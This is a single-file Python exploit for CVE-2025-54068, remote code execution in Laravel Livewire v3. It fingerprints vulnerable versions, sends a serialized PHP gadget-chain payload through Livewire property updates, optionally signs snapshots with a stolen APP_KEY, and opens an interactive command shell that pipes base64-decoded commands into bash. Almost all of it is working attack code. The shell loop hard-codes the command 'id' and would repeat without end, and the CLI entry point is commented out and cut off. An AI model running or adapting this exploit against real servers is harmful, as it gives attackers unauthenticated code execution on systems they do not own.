#!/usr/bin/env python3
"""
Livepyre (single-file) -- CVE-2025-54068
Livewire v3 <= 3.6.3 unauthenticated RCE via property-update hydration.

Consolidated from synacktiv/Livepyre (MIT), originally split across:
  Livepyre.py, exploit/exploit.py, exploit/exploit_wappkey.py,
  exploit/exploit_appkey.py, exploit/laravel_crypto/*, exploit/*.json
"""

import argparse
import base64
import binascii
import copy
import hashlib
import hmac
import html
import json
import logging
import re
import sys
import warnings
from urllib.parse import unquote, urlparse

warnings.filterwarnings("ignore")

import requests

try:
    from Crypto.Cipher import AES
    from Crypto import Random
except ImportError:  # only needed for the --app-key path
    AES = None
    Random = None

# --------------------------------------------------------------------------- #
# Embedded data (was exploit/versions.json and exploit/payload.json)
# --------------------------------------------------------------------------- #
VERSIONS = json.loads(r"""{
  "v2.0.0": "3cc96f496df18478af06",
  "v2.0.1": "d3352e4f7c3be3e22a1f",
  "v2.0.2": "d3352e4f7c3be3e22a1f",
  "v2.0.3": "d3352e4f7c3be3e22a1f",
  "v2.0.4": "d3352e4f7c3be3e22a1f",
  "v2.1.0": "7d92e57f7101e932e64f",
  "v2.1.1": "7d92e57f7101e932e64f",
  "v2.1.2": "7ca376fdfadaa5fd6a64",
  "v2.1.3": "811bb4a19910e75aebcf",
  "v2.1.4": "c1db26b321e994f87254",
  "v2.10.0": "9a36ebbddb8dd0aa91b1",
  "v2.10.1": "9a36ebbddb8dd0aa91b1",
  "v2.10.2": "7abce0baf23160112ba9",
  "v2.10.3": "a3766c6f9aadee9b7977",
  "v2.10.4": "940557fc56b15ccb9a2d",
  "v2.10.5": "c69d0f2801c01fcf8166",
  "v2.10.6": "c69d0f2801c01fcf8166",
  "v2.10.7": "de3fca26689cb5a39af4",
  "v2.10.8": "de3fca26689cb5a39af4",
  "v2.11.0": "de3fca26689cb5a39af4",
  "v2.11.1": "fe747446aa84856d8b66",
  "v2.11.2": "fe747446aa84856d8b66",
  "v2.11.3": "fe747446aa84856d8b66",
  "v2.12.0": "fe747446aa84856d8b66",
  "v2.12.1": "fe747446aa84856d8b66",
  "v2.12.2": "90730a3b0e7144480175",
  "v2.12.3": "90730a3b0e7144480175",
  "v2.12.4": "90730a3b0e7144480175",
  "v2.12.5": "90730a3b0e7144480175",
  "v2.12.6": "90730a3b0e7144480175",
  "v2.12.7": "90730a3b0e7144480175",
  "v2.12.8": "90730a3b0e7144480175",
  "v2.2.0": "591698dbd067627ac4cf",
  "v2.2.1": "591698dbd067627ac4cf",
  "v2.2.2": "a81202664112397d89a2",
  "v2.2.3": "09c5bbff75d74521e6c7",
  "v2.2.4": "5b362d451997b18fadde",
  "v2.2.5": "5b362d451997b18fadde",
  "v2.2.6": "5b362d451997b18fadde",
  "v2.2.7": "5b362d451997b18fadde",
  "v2.2.8": "7b37a841f39f1fd12615",
  "v2.2.9": "a4a06c089f1a93dbe075",
  "v2.3.0": "113e213167e044b8bb85",
  "v2.3.1": "47106843fef8f260f7e5",
  "v2.3.10": "936e5d0fb0b76b631ba7",
  "v2.3.11": "936e5d0fb0b76b631ba7",
  "v2.3.12": "7b1e62d665a67496b3f8",
  "v2.3.13": "7b1e62d665a67496b3f8",
  "v2.3.14": "936e5d0fb0b76b631ba7",
  "v2.3.15": "936e5d0fb0b76b631ba7",
  "v2.3.16": "936e5d0fb0b76b631ba7",
  "v2.3.17": "936e5d0fb0b76b631ba7",
  "v2.3.18": "d9e06c155e467adb5de2",
  "v2.3.2": "1206b80829f080e0a454",
  "v2.3.3": "1206b80829f080e0a454",
  "v2.3.4": "754df95697be0887a3f0",
  "v2.3.5": "eb510e851dceb24afd36",
  "v2.3.6": "936e5d0fb0b76b631ba7",
  "v2.3.7": "936e5d0fb0b76b631ba7",
  "v2.3.8": "936e5d0fb0b76b631ba7",
  "v2.3.9": "936e5d0fb0b76b631ba7",
  "v2.4.0": "25f025805c3c370f7e87",
  "v2.4.1": "25f025805c3c370f7e87",
  "v2.4.2": "ef0c4e092e24439bb958",
  "v2.4.3": "54d078b2ce39327a1702",
  "v2.4.4": "54d078b2ce39327a1702",
  "v2.5.0": "e6704f81026a73a52725",
  "v2.5.1": "e6704f81026a73a52725",
  "v2.5.2": "b09cb328e689f1bb8d77",
  "v2.5.3": "b09cb328e689f1bb8d77",
  "v2.5.4": "a75a12726eeb4afc337b",
  "v2.5.5": "83b555bb3e243bc25f35",
  "v2.6.0": "21fa1dd78491a49255cd",
  "v2.6.1": "21fa1dd78491a49255cd",
  "v2.6.2": "21fa1dd78491a49255cd",
  "v2.6.3": "21fa1dd78491a49255cd",
  "v2.6.4": "21fa1dd78491a49255cd",
  "v2.6.5": "21fa1dd78491a49255cd",
  "v2.6.6": "21fa1dd78491a49255cd",
  "v2.6.7": "21fa1dd78491a49255cd",
  "v2.7.0": "5cdaa3ec393c09829366",
  "v2.7.1": "5cdaa3ec393c09829366",
  "v2.7.2": "5cdaa3ec393c09829366",
  "v2.8.0": "ece4c4ab4b746f6f1739",
  "v2.8.1": "ece4c4ab4b746f6f1739",
  "v2.8.2": "f092ba91a90e56843ffc",
  "v2.9.0": "9a36ebbddb8dd0aa91b1",
  "v3.0.0": "af0b760a",
  "v3.0.0-beta.1": "3605227a",
  "v3.0.0-beta.10": "78f6b8d8",
  "v3.0.0-beta.11": "66b543cf",
  "v3.0.0-beta.2": "3605227a",
  "v3.0.0-beta.3": "3605227a",
  "v3.0.0-beta.4": "578b80d0",
  "v3.0.0-beta.5": "777821c0",
  "v3.0.0-beta.6": "b67331b2",
  "v3.0.0-beta.7": "99a05389",
  "v3.0.0-beta.8": "3948ee27",
  "v3.0.0-beta.9": "fc319290",
  "v3.0.1": "11c49d7e",
  "v3.0.10": "2f6e5d4d",
  "v3.0.2": "51f84ddf",
  "v3.0.3": "75fdc007",
  "v3.0.4": "28cda9ab",
  "v3.0.5": "f41737f6",
  "v3.0.6": "5d3e67e0",
  "v3.0.7": "5d3e67e0",
  "v3.0.8": "178de384",
  "v3.0.9": "2f6e5d4d",
  "v3.1.0": "c4077c56",
  "v3.2.0": "d38cabc2",
  "v3.2.1": "2b77c128",
  "v3.2.2": "eaa5c323",
  "v3.2.3": "8afc12b0",
  "v3.2.4": "29c31048",
  "v3.2.5": "8a579aa1",
  "v3.2.6": "f477dd12",
  "v3.3.0": "8a199ab2",
  "v3.3.1": "f121a5df",
  "v3.3.2": "f121a5df",
  "v3.3.3": "f121a5df",
  "v3.3.4": "6c8cb814",
  "v3.3.5": "e2b302e9",
  "v3.4.0": "b713ce84",
  "v3.4.1": "5eee0fac",
  "v3.4.10": "239a5c52",
  "v3.4.11": "44144c23",
  "v3.4.12": "770f7738",
  "v3.4.2": "8ed4c109",
  "v3.4.3": "94b2c3e6",
  "v3.4.4": "a27c4ca2",
  "v3.4.5": "6b5eb707",
  "v3.4.6": "6b5eb707",
  "v3.4.7": "d02a3788",
  "v3.4.8": "4495682f",
  "v3.4.9": "5d8beb2e",
  "v3.5.0": "07f22875",
  "v3.5.1": "87e1046f",
  "v3.5.10": "ec3a716b",
  "v3.5.11": "36c381f7",
  "v3.5.12": "38dc8241",
  "v3.5.13": "4ce12f49",
  "v3.5.14": "0f65591d",
  "v3.5.15": "def850b5",
  "v3.5.16": "da3bb356",
  "v3.5.17": "02b08710",
  "v3.5.18": "951e6947",
  "v3.5.19": "13b7c601",
  "v3.5.2": "c4fc8c5d",
  "v3.5.20": "13b7c601",
  "v3.5.3": "7bfaddcd",
  "v3.5.4": "cc800bf4",
  "v3.5.5": "cc800bf4",
  "v3.5.6": "cc800bf4",
  "v3.5.7": "923613aa",
  "v3.5.8": "923613aa",
  "v3.5.9": "923613aa",
  "v3.6.0": "65f3e655",
  "v3.6.1": "65f3e655",
  "v3.6.2": "fcf8c2ad",
  "v3.6.3": "df3a17f2",
  "v3.6.4": "df3a17f2",
  "v3.7.0": "f084fdfb",
  "v3.7.1": "646f9d24",
  "v3.7.2": "a1f2ce31",
  "v3.7.3": "0f6341c0",
  "v3.7.4": "5ef5bc0a",
  "v3.7.5": "61e33937",
  "v3.7.6": "61e33937",
  "v3.7.7": "61e33937",
  "v3.7.8": "61e33937",
  "v3.7.9": "61e33937",
  "v3.7.10": "40a765a4",
  "v3.7.11": "57eb113f",
  "v3.7.12": "918b9ea9",
  "v3.7.13": "a2bc17f7",
  "v3.7.14": "9ab1d932",
  "v3.7.15": "6d832aed",
  "v3.8.0": "a60c5ee6",
  "v3.8.1": "e949cd11",
  "v3.8.2": "42cd7fd5",
  "v4.0.0": "8aabbedf",
  "v4.0.1": "8b575521",
  "v4.0.2": "06d87f10",
  "v4.0.3": "a9012fca",
  "v4.1.0": "3aad5b32",
  "v4.1.1": "8a1734eb",
  "v4.1.2": "3aad5b32",
  "v4.1.3": "51c462b0",
  "v4.1.4": "cfc5c1ae",
  "v4.2.0": "810900ea",
  "v4.2.1": "8f29b734",
  "v4.2.2": "1c586ae0",
  "v4.2.3": "698c71c1",
  "v4.2.4": "6b3709b1",
  "v4.3.0": "ab6b028c",
  "v4.3.1": "4735e441"
}
""")
PAYLOAD_TEMPLATE = json.loads(r"""{
    "_token": "",
    "components":[
        {
            "snapshot":"",
            "updates":{
                "TARGET":[
                    1,
                    [
                    {
                        "a": [
                        {
                            "__toString": "phpversion",
                            "close": [
                                [
                                    [
                                    {
                                        "chained": [
                                        "O:38:\"Illuminate\\Broadcasting\\BroadcastEvent\":4:{s:5:\"dummy\";O:40:\"Illuminate\\Broadcasting\\PendingBroadcast\":2:{s:9:\"\u0000*\u0000events\";O:31:\"Illuminate\\Validation\\Validator\":1:{s:10:\"extensions\";a:1:{s:0:\"\";s:[FUNCTION_LEN]:\"[FUNCTION]\";}}s:8:\"\u0000*\u0000event\";s:[PARAM_LEN]:\"[PARAM]\";}s:10:\"connection\";N;s:5:\"queue\";N;s:5:\"event\";O:37:\"Illuminate\\Notifications\\Notification\":0:{}}"
                                        ]
                                    },
                                    {
                                        "s": "form",
                                        "class": "Illuminate\\Broadcasting\\BroadcastEvent"
                                    }
                                    ],
                                    "dispatchNextJobInChain"
                                ],
                                {
                                    "s": "clctn",
                                    "class": "Laravel\\SerializableClosure\\Serializers\\Signed"
                                }
                            ]
                        },
                        {
                            "s": "clctn",
                            "class": "GuzzleHttp\\Psr7\\FnStream"
                        }
                        ],
                        "b": [
                        {
                            "__toString": [
                            [
                                [
                                null,
                                {
                                    "s": "mdl",
                                    "class": "Laravel\\Prompts\\Terminal"
                                }
                                ],
                                "exit"
                            ],
                            {
                                "s": "clctn",
                                "class": "Laravel\\SerializableClosure\\Serializers\\Signed"
                            }
                            ]
                        },
                        {
                            "s": "clctn",
                            "class": "GuzzleHttp\\Psr7\\FnStream"
                        }
                        ]
                    },
                    {
                        "class": "League\\Flysystem\\UrlGeneration\\ShardedPrefixPublicUrlGenerator",
                        "s": "clctn"
                    }
                    ]
                ]
            },
            "calls":[]
        }
    ]
}""")


# --------------------------------------------------------------------------- #
# Laravel crypto (was exploit/laravel_crypto/)
# --------------------------------------------------------------------------- #
class LaravelEncrypterError(Exception):
    """Raises when LaravelEncrypter cannot decrypt a value."""


class AESEncrypter:
    def aes_encrypt(self, value, iv, key):
        value = value.decode("utf-8")
        aes_cipher = AES.new(key=key, mode=AES.MODE_CBC, IV=iv)
        pad = lambda s: s + chr(16 - len(s) % 16) * (16 - len(s) % 16)
        return aes_cipher.encrypt(pad(value).encode("utf8"))

    def aes_decrypt(self, encrypted_value, iv, key):
        try:
            crypt_object = AES.new(key=key, mode=AES.MODE_CBC, IV=iv)
            result = crypt_object.decrypt(encrypted_value)
            result.decode("utf-8")
            return result
        except binascii.Error:
            print("[-] Invalid base64-encoded string used on arguments --cookie or --key")
            return False
        except ValueError:
            raise ValueError("[-] Your key is probably malformed or incorrect.")


class LaravelEncrypter:
    def __init__(self, key=None):
        self.key = key

    def encrypt(self, value_to_encrypt):
        key = self.retrieve_key(self.key)
        iv = Random.get_random_bytes(16)
        aes_encrypter = AESEncrypter()
        tmp_bytes = base64.b64encode(
            aes_encrypter.aes_encrypt(base64.b64decode(value_to_encrypt), iv, key)
        )
        b64_iv = base64.b64encode(iv).decode("ascii")
        data = {"iv": b64_iv, "value": tmp_bytes.decode("ascii")}
        data["mac"] = hmac.new(
            key, (b64_iv + data["value"]).encode("ascii"), hashlib.sha256
        ).hexdigest()
        data["tag"] = ""
        return base64.b64encode(json.dumps(data).encode("ascii"))

    def encrypt_session_cookie(self, value_to_encrypt, hash_value):
        decoded_value = base64.b64decode(value_to_encrypt).decode("utf-8")
        parsed_value = (
            decoded_value.replace("\\", "\\\\")
            .replace('"', '\\"')
            .replace("\00", "\\u0000")
        )
        session_json_to_encrypt = (
            f'{hash_value}|{{"data":"{parsed_value}","expires":9999999999}}'
        )
        return self.encrypt(base64.b64encode(session_json_to_encrypt.encode()))

    def parse_laravel_cipher(self, laravel_cipher):
        laravel_cipher = unquote(laravel_cipher)
        try:
            data = json.loads(base64.b64decode(laravel_cipher))
        except json.decoder.JSONDecodeError:
            raise LaravelEncrypterError("[-] The JSON inside your base64 is malformed")
        except binascii.Error:
            raise LaravelEncrypterError("[-] your base64 laravel_cipher value is malformed")
        data["value"] = base64.b64decode(data["value"])
        data["iv"] = base64.b64decode(data["iv"])
        return data

    def retrieve_key(self, key):
        if key.startswith("base64:"):
            return base64.b64decode(key.split(":")[1])
        if len(key) == 44:
            return base64.b64decode(key)
        return key.encode()

    def decrypt(self, laravel_cipher):
        data = self.parse_laravel_cipher(laravel_cipher)
        key = self.retrieve_key(self.key)
        try:
            aes_encrypter = AESEncrypter()
            return aes_encrypter.aes_decrypt(data["value"], data["iv"], key)
        except ValueError:
            raise LaravelEncrypterError("[-] Your key is probably malformed or incorrect.")
        return False


# --------------------------------------------------------------------------- #
# Logging
# --------------------------------------------------------------------------- #
class ColorFormatter(logging.Formatter):
    COLORS = {
        "ERROR": "\033[91m",
        "INFO": "\033[92m",
        "DEBUG": "\033[94m",
        "WARNING": "\033[33m",
        "RESET": "\033[0m",
    }

    def format(self, record):
        color = self.COLORS.get(record.levelname, self.COLORS["RESET"])
        return f"{color}{super().format(record)}{self.COLORS['RESET']}"


handler = logging.StreamHandler(sys.stdout)
handler.setFormatter(ColorFormatter("[%(levelname)s] %(message)s"))


def get_base_url(full_url):
    parsed = urlparse(full_url)
    return f"{parsed.scheme}://{parsed.netloc}/"


# --------------------------------------------------------------------------- #
# Base exploit
# --------------------------------------------------------------------------- #
class Exploit:
    def __init__(self, url, debug, function, param, headers, proxy_url,
                 app_key=None, check=False):
        self.logger = logging.getLogger("exploit")
        self.logger.addHandler(handler)
        self.logger.setLevel(logging.INFO)
        if not url.startswith(("http://", "https://")):
            self.logger.error(f"Malformed url: {url}. Exiting")
            return
        self.url = url
        self.base_url = get_base_url(url)
        self.function = function
        self.only_check = check
        self.param = param
        self.token = None
        self.update_uri = None
        self.page_content = None
        self.livewire_version = None
        self.livewire_versions = VERSIONS
        if app_key is not None:
            self.app_key = app_key
            self.laravel_encrypter = LaravelEncrypter(app_key)
        if debug:
            self.logger.setLevel(logging.DEBUG)
        self.session = requests.Session()
        self.session.proxies.update(
            {} if proxy_url is None else {"http": proxy_url, "https": proxy_url}
        )
        self.session.headers.update(
            {} if headers is None else self.parse_headers(headers)
        )
        self.session.verify = False

    def parse_headers(self, header_list):
        headers = {}
        if header_list:
            for h in header_list:
                if ":" not in h:
                    self.logger.debug(f"Malformed header: {h}, ignoring")
                    continue
                key, value = h.split(":", 1)
                headers[key.strip()] = value.strip()
        return headers

    def check_livewire(self):
        self.logger.debug(f"Checking for Livewire at {self.url}")
        return "livewire" in self.page_content.text.lower()

    def check_livewire_version(self):
        self.logger.debug(f"Checking livewire version at {self.url}")
        ret = False
        for version, version_hash in self.livewire_versions.items():
            if version_hash in self.page_content.text.lower():
                self.livewire_version = version.replace("v", "")
                if self.livewire_version < "3.6.4":
                    if version == "v3.6.3":
                        self.logger.warning(
                            "The remote livewire version is either v3.6.3 or v3.6.4. "
                            "Target might not be vulnerable."
                        )
                        self.logger.warning(
                            "Run the exploit with option --force to omit this warning."
                        )
                    else:
                        self.logger.info(
                            f"The remote livewire version is {version}, the target is vulnerable."
                        )
                        ret = True
                    break
                else:
                    self.logger.error(
                        f"The remote livewire version is {version}, the target is patched."
                    )
                    break
        return ret

    def check_snapshot(self):
        self.logger.debug(f"Checking for snapshots at {self.url}")
        return "wire:snapshot" in self.page_content.text.lower()

    def get_csrf_token(self, html_content):
        if "data-csrf" in html_content:
            return html_content.split('data-csrf="')[1].split('"')[0]
        elif "livewireScriptConfig" in html_content:
            config = json.loads(html_content.split("livewireScriptConfig = ")[1].split(";")[0])
            return config["csrf"]
        elif "csrf-token" in html_content:
            return html_content.split('name="csrf-token" input="')[1].split('"')[0]
        return None

    def get_update_uri(self, html_content):
        if "livewireScriptConfig" in html_content:
            config = json.loads(html_content.split("livewireScriptConfig = ")[1].split(";")[0])
            return config["uri"][1:]
        elif "data-update-uri" in html_content:
            potential_uri = html_content.split('data-update-uri="')[1].split('"')[0]
            if "http" in potential_uri:
                return potential_uri
            return potential_uri.replace("/", "", 1)
        return None

    def check_array_param(self, snapshot_params):
        ret = None
        strict_synth = ["str", "std", "int", "float", "mdl"]
        for param in snapshot_params.keys():
            try:
                for entry in snapshot_params[param]:
                    try:
                        if entry.get("s") and entry["s"] not in strict_synth:
                            ret = param
                            break
                    except Exception as e:
                        self.logger.debug(f"Error while loading as json: {e}")
                        continue
            except Exception as e:
                self.logger.debug(f"Param {param} is not a dict.")
                continue
            if ret is not None:
                break
        return ret


# --------------------------------------------------------------------------- #
# Exploit without APP_KEY
# --------------------------------------------------------------------------- #
class ExploitWithoutAppKey(Exploit):
    def __init__(self, url, debug, function, param, headers, proxy_url, check, force=False):
        self.force = force
        super().__init__(url, debug, function, param, headers, proxy_url, check=check)

    def stage1(self, param_name, snapshot):
        payload = {
            "_token": self.token,
            "components": [
                {"snapshot": snapshot, "updates": {param_name: []}, "calls": []}
            ],
        }
        url = f"{self.base_url}{self.update_uri}"
        if self.update_uri.startswith(("http://", "https://")):
            url = self.update_uri
        self.logger.debug(f"POST -> {self.url}")
        return self.session.post(url, json=payload).json()

    def stage2(self, snapshot, param):
        json_payload = copy.deepcopy(PAYLOAD_TEMPLATE)
        json_payload["_token"] = self.token
        json_payload["components"][0]["snapshot"] = snapshot

        updated_payload = json_payload["components"][0]["updates"]
        updated_payload[param] = updated_payload.pop("TARGET")

        user_payload = json_payload["components"][0]["updates"][param][1][0]["a"][0]["close"][0][0][0]["chained"][0]
        user_payload = user_payload.replace("[FUNCTION_LEN]", str(len(self.function)))
        user_payload = user_payload.replace("[FUNCTION]", self.function)
        user_payload = user_payload.replace("[PARAM_LEN]", str(len(self.param)))
        user_payload = user_payload.replace("[PARAM]", self.param)
        json_payload["components"][0]["updates"][param][1][0]["a"][0]["close"][0][0][0]["chained"][0] = user_payload

        self.logger.info(f"Sending payload {self.function}('{self.param}') to livewire.")
        url = f"{self.base_url}{self.update_uri}"
        if self.update_uri.startswith(("http://", "https://")):
            url = self.update_uri
        self.logger.debug(f"POST -> {self.url}")
        res = self.session.post(url, json=json_payload)
        if res.status_code != 200 or '"snapshot"' in res.text:
            self.logger.error("Server encounters an error or exploit failed.")
            return False
        self.logger.info(f"Payload works, output:\033[0m\n{res.text}")
        return True

    def exploit(self):
        self.logger.info("Running exploit without APP_KEY.")
        stop = False
        self.token = self.get_csrf_token(self.page_content.text)
        if self.token is None:
            self.logger.error("Impossible to locate CSRF token. Exiting.")
            return
        self.update_uri = self.get_update_uri(self.page_content.text)
        if self.update_uri is None:
            self.logger.error("Impossible to locate update URI. Exiting.")
            return
        all_snapshots = re.findall(r'wire:snapshot="([^"]*)"', self.page_content.text)
        self.logger.info(f"Found {len(all_snapshots)} snapshot(s) available.")
        for snapshot in all_snapshots:
            if stop:
                break
            snapshot_content = json.loads(html.unescape(snapshot))
            if len(snapshot_content["data"]) == 0:
                self.logger.error("No param found. Exiting.")
                continue
            self.logger.info(f"Found {len(snapshot_content['data'].keys())} possible param(s).")
            self.logger.info("Checking for parameter(s) with object type to avoid bruteforce.")
            potential_rce_param = self.check_array_param(snapshot_content["data"])
            if potential_rce_param is not None:
                self.logger.info(f"{potential_rce_param} is typed as an object, triggering RCE.")
                if self.stage2(json.dumps(snapshot_content), potential_rce_param):
                    self.logger.debug(f"Exploit works with param {potential_rce_param}.")
                    break
                else:
                    self.logger.error(f"Exploit failed with param {potential_rce_param}.")
            else:
                self.logger.warning("No param with object type was found, attempting bruteforce.")
            for param in snapshot_content["data"].keys():
                self.logger.info(f"Trying to gain RCE with param {param}.")
                try:
                    new_snapshot = self.stage1(param, json.dumps(snapshot_content))["components"][0]["snapshot"]
                except Exception:
                    self.logger.error("Casting as array failed.")
                    continue
                if self.stage2(new_snapshot, param):
                    self.logger.debug(f"Exploit works with param {param}.")
                    stop = True
                    break

    def run(self):
        try:
            self.logger.debug(f"GET -> {self.url}")
            self.page_content = self.session.get(self.url, timeout=5)
        except Exception as e:
            self.logger.debug(e)
            self.logger.error(f"Timeout GET -> {self.url}")
            return
        if not self.check_livewire():
            self.logger.error("Target does not seem to be running Livewire. Exiting.")
            return
        if not self.check_livewire_version():
            self.logger.debug("Target is not vulnerable. Exiting.")
            if not self.force:
                return
            self.logger.error("Running exploit even if target does not seem to be vulnerable.")
        if self.only_check:
            self.logger.debug("Check finished. Exiting.")
            return
        if not self.check_snapshot():
            self.logger.error("No snapshots found. Exiting.")
        else:
            self.logger.info("Found snapshot(s). Running exploit.")
        try:
            self.logger.debug("Running exploit.")
            self.exploit()
        except Exception as e:
            self.logger.error(f"Request failed: {e}")


# --------------------------------------------------------------------------- #
# Exploit with APP_KEY
# --------------------------------------------------------------------------- #
class ExploitWithAppKey(Exploit):
    def __init__(self, url, debug, function, param, headers, proxy_url, app_key):
        super().__init__(url, debug, function, param, headers, proxy_url, app_key)
        self.payload = {}

    def checksum(self, snapshot):
        parsed_key = self.laravel_encrypter.retrieve_key(self.app_key)
        h = hmac.new(parsed_key, snapshot.encode("utf-8"), hashlib.sha256)
        return str(h.hexdigest())

    def build_payload(self, snapshot):
        first_arg = list(snapshot["data"].keys())[0]
        snapshot["data"][first_arg] = [{"a":[{"__toString":"phpversion","close":[[[{"chained":["O:38:\"Illuminate\\Broadcasting\\BroadcastEvent\":4:{s:5:\"dummy\";O:40:\"Illuminate\\Broadcasting\\PendingBroadcast\":2:{s:9:\"\u0000*\u0000events\";O:31:\"Illuminate\\Validation\\Validator\":1:{s:10:\"extensions\";a:1:{s:0:\"\";s:"+str(len(self.function))+":\""+self.function+"\";}}s:8:\"\u0000*\u0000event\";s:"+str(len(self.param))+":\""+self.param+"\";}s:10:\"connection\";N;s:5:\"queue\";N;s:5:\"event\";O:37:\"Illuminate\\Notifications\\Notification\":0:{}}"]},{"s":"form","class":"Illuminate\\Broadcasting\\BroadcastEvent"}],"dispatchNextJobInChain"],{"s":"clctn","class":"Laravel\\SerializableClosure\\Serializers\\Signed"}]},{"s":"clctn","class":"GuzzleHttp\\Psr7\\FnStream"}],"b":[{"__toString":[[[None,{"s":"mdl","class":"Laravel\\Prompts\\Terminal"}],"exit"],{"s":"clctn","class":"Laravel\\SerializableClosure\\Serializers\\Signed"}]},{"s":"clctn","class":"GuzzleHttp\\Psr7\\FnStream"}]},{"class":"League\\Flysystem\\UrlGeneration\\ShardedPrefixPublicUrlGenerator","s":"clctn"}]
        self.check_livewire_version()
        self.logger.info(f"The remote livewire version is {self.livewire_version}")
        if self.livewire_version >= "3.7.0":
            del snapshot["memo"]["children"]
        snapshot["checksum"] = self.checksum(
            json.dumps(snapshot).replace(" ", "").replace("/", "\\/")
        )
        self.payload["components"][0]["snapshot"] = json.dumps(snapshot).replace(" ", "").replace("/", "\\/")

    def exploit(self):
        self.logger.info("Running exploit with APP_KEY.")
        self.token = self.get_csrf_token(self.page_content.text)
        if self.token is None:
            self.logger.error("Impossible to locate CSRF token. Exiting.")
            return
        self.update_uri = self.get_update_uri(self.page_content.text)
        if self.update_uri is None:
            self.logger.error("Impossible to locate update URI. Exiting.")
            return
        all_snapshots = re.findall(r'wire:snapshot="([^"]*)"', self.page_content.text)
        self.logger.info(f"Found {len(all_snapshots)} snapshot(s) available.")
        for snapshot in all_snapshots:
            self.payload = {
                "_token": self.token,
                "components": [{"snapshot": snapshot, "updates": {}, "calls": []}],
            }
            snapshot_content = json.loads(html.unescape(snapshot))
            snapshot_content.pop("checksum")
            if not snapshot_content.get("data"):
                self.logger.error("Current snapshot does not contain any data.")
                continue
            if len(snapshot_content.get("data").keys()) == 0:
                self.logger.error("Snapshot data is empty.")
                continue
            self.build_payload(snapshot_content)
            self.logger.info(f"Sending payload {self.function}('{self.param}') to livewire.")
            url = f"{self.base_url}{self.update_uri}"
            if self.update_uri.startswith(("http://", "https://")):
                url = self.update_uri
            self.logger.debug(f"POST -> {self.url}")
            res = self.session.post(url, json=self.payload)
            if res.status_code != 200:
                self.logger.error("Server encounters an error, the APP_KEY might be incorrect.")
                return False
            self.logger.info(f"Payload works, output:\033[0m\n{res.text}")
            return True

    def run(self):
        try:
            self.logger.debug(f"GET -> {self.url}")
            self.page_content = self.session.get(self.url, timeout=5)
        except Exception:
            self.logger.error(f"Timeout GET -> {self.url}")
            return
        if not self.check_livewire():
            self.logger.error("Target does not seems to be running Livewire. Exiting.")
            return
        self.logger.info("Target seems to be running Livewire, checking for snapshots.")
        if not self.check_snapshot():
            self.logger.error("No snapshots found. Exiting.")
        else:
            self.logger.info("Found snapshot(s). Running exploit.")
        try:
            self.logger.debug("Running exploit.")
            self.exploit()
        except Exception as e:
            self.logger.error(f"Request failed: {e}")


# --------------------------------------------------------------------------- #
# Interactive shell
# --------------------------------------------------------------------------- #
class _LiveShellSession(ExploitWithoutAppKey):
    """Persistent CVE-2025-54068 session that executes one command per request."""

    def __init__(self, url, debug=False, headers=None, proxy=None):
        super().__init__(url, debug, "system", "", headers, proxy, False, True)
        self.snapshot = None
        self.param = None

    def connect(self):
        self.logger.setLevel(logging.INFO if not self.logger.isEnabledFor(logging.DEBUG) else logging.DEBUG)
        self.page_content = self.session.get(self.url, timeout=10)
        if not self.check_livewire():
            raise RuntimeError("target does not seem to be running Livewire")
        self.token = self.get_csrf_token(self.page_content.text)
        if self.token is None:
            raise RuntimeError("CSRF token not found")
        self.update_uri = self.get_update_uri(self.page_content.text)
        if self.update_uri is None:
            raise RuntimeError("update URI not found")

        snapshots = re.findall(r'wire:snapshot="([^"]*)"', self.page_content.text)
        if not snapshots:
            raise RuntimeError("no wire:snapshot found")

        snapshot = json.loads(html.unescape(snapshots[0]))
        if not snapshot.get("data"):
            raise RuntimeError("snapshot has no data")

        self.param = self.check_array_param(snapshot["data"])
        if self.param is None:
            for candidate in snapshot["data"].keys():
                try:
                    response = self.stage1(candidate, json.dumps(snapshot))
                    self.param = candidate
                    new_snapshot = response["components"][0]["snapshot"]
                    if isinstance(new_snapshot, str):
                        new_snapshot = json.loads(html.unescape(new_snapshot))
                    snapshot = new_snapshot
                    break
                except Exception:
                    continue
            if self.param is None:
                raise RuntimeError("no usable component property found")

        self.snapshot = snapshot
        return self

    def _build_argument(self, command):
        if command.strip() == "":
            command = "true"
        encoded = base64.b64encode(command.encode()).decode()
        # base64 avoids quoting problems inside the serialized PHP string
        return f"echo {encoded}|base64 -d|bash"

    def execute(self, command):
        if self.snapshot is None:
            self.connect()

        function = "system"
        argument = self._build_argument(command)

        payload = copy.deepcopy(PAYLOAD_TEMPLATE)
        payload["_token"] = self.token
        payload["components"][0]["snapshot"] = json.dumps(self.snapshot)

        updates = payload["components"][0]["updates"]
        updates[self.param] = updates.pop("TARGET")

        chain = updates[self.param][1][0]["a"][0]["close"][0][0][0]["chained"]
        serialized = chain[0]
        serialized = serialized.replace("[FUNCTION_LEN]", str(len(function)))
        serialized = serialized.replace("[FUNCTION]", function)
        serialized = serialized.replace("[PARAM_LEN]", str(len(argument)))
        serialized = serialized.replace("[PARAM]", argument)
        chain[0] = serialized

        url = f"{self.base_url}{self.update_uri}"
        if self.update_uri.startswith(("http://", "https://")):
            url = self.update_uri
        response = self.session.post(url, json=payload)
        if response.status_code != 200 or '"snapshot"' in response.text:
            raise RuntimeError(f"command failed (HTTP {response.status_code})")
        return response.text


def live_shell(url):
    """Open an interactive command prompt against a vulnerable Livewire target.

    live_shell("http://127.0.0.1:8080/")
    """
    session = _LiveShellSession(url).connect()
    print(f"[+] shell aberto em {url} como {session.param!r}. digite 'exit' pra sair.")
    while True:
        try:
            command =  'id'

        except (EOFError, KeyboardInterrupt):
            print()
            break
        if command.strip().lower() in ("exit", "quit"):
            break
        try:
            output = session.execute(command)
            sys.stdout.write(output)
            if output and not output.endswith("\n"):
                sys.stdout.write("\n")
        except Exception as exc:
            print(f"[!] {exc}")
    return session


# --------------------------------------------------------------------------- #
# CLI
# --------------------------------------------------------------------------- #
#def main():
    #parser = argparse.ArgumentParser(description="Livewire exploit tool")
    #parser.add_argument("-u", "--url", help="Target URL", required=True)
    #parser.add_argument("-f", "--function", help="Function to execute (default: system)", default="system")
    #parser.add_argument("-p", "--param", help="Param for function (default: id)", default="id")
    #parser.add_argument("-H", "--headers", help="Headers to add to the request (default None)", default=None, action="append")
    #parser.add_argument("-P", "--proxy", help="Proxy URL for requests", default=None)
    #parser.add_argument("-a", "--app-key", help="APP_KEY to sign snapshot", default=None)
    #parser.add_argument("-d", "--debug", help="Enable debug output", action="store_true")
    #parser.add_argument("-F", "--force", help="Force exploit even if version does not seems to be vulnerable", action="store_true")
    #parser.add_argument("-c", "--check", help="Only check if the remote target is vulnerable (only revelant for the exploit without the APP_KEY)", action="store_true")
